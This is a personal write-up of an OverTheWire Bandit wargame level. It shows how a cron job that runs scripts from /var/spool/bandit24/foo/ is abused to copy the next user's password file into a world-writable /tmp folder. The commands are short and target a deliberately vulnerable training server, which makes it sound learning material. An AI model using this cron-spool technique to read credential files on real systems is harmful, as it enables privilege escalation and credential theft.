## Bandit Level 23 → 24

**Challenge:** Retrieve the password for `bandit24` by exploiting a cron job in `/etc/cron.d/` that runs `/usr/bin/cronjob_bandit24.sh`, which executes scripts placed inside `/var/spool/bandit24/foo/` under `bandit24`'s privileges.

**Problem:** The `bandit23` user cannot read `/etc/bandit_pass/bandit24` directly. To extract it, I had to write a custom Bash script, give `bandit24` permission to both execute the script and write the result somewhere I could read, and avoid leaving behind an empty file owned by `bandit23` when testing.

**Solution:**
```bash
cat /etc/cron.d/cronjob_bandit24
cat /usr/bin/cronjob_bandit24.sh

mkdir /tmp/<WORKDIR>
chmod 777 /tmp/<WORKDIR>
cd /tmp/<WORKDIR>

nano <SCRIPT>.sh
# Content of <SCRIPT>.sh:
# #!/bin/bash
# cat /etc/bandit_pass/bandit24 > /tmp/<WORKDIR>/output.txt

chmod 755 <SCRIPT>.sh
cp <SCRIPT>.sh /var/spool/bandit24/foo/

# Wait ~1 minute for cron to execute
cat /tmp/<WORKDIR>/output.txt
```

**What I learned:** Creating a custom script with `nano` requires a valid shebang (`#!/bin/bash`), executable and readable permissions (`755`) for the cron user, and a writable output directory (`chmod 777` in a temporary workspace inside `/tmp/`). Testing the script manually with `>` creates an empty file owned by the current user that can block the cron job from writing to it unless removed first. Copying (`cp`) instead of moving (`mv`) keeps the original script intact for quick debugging if the cron job deletes processed files.
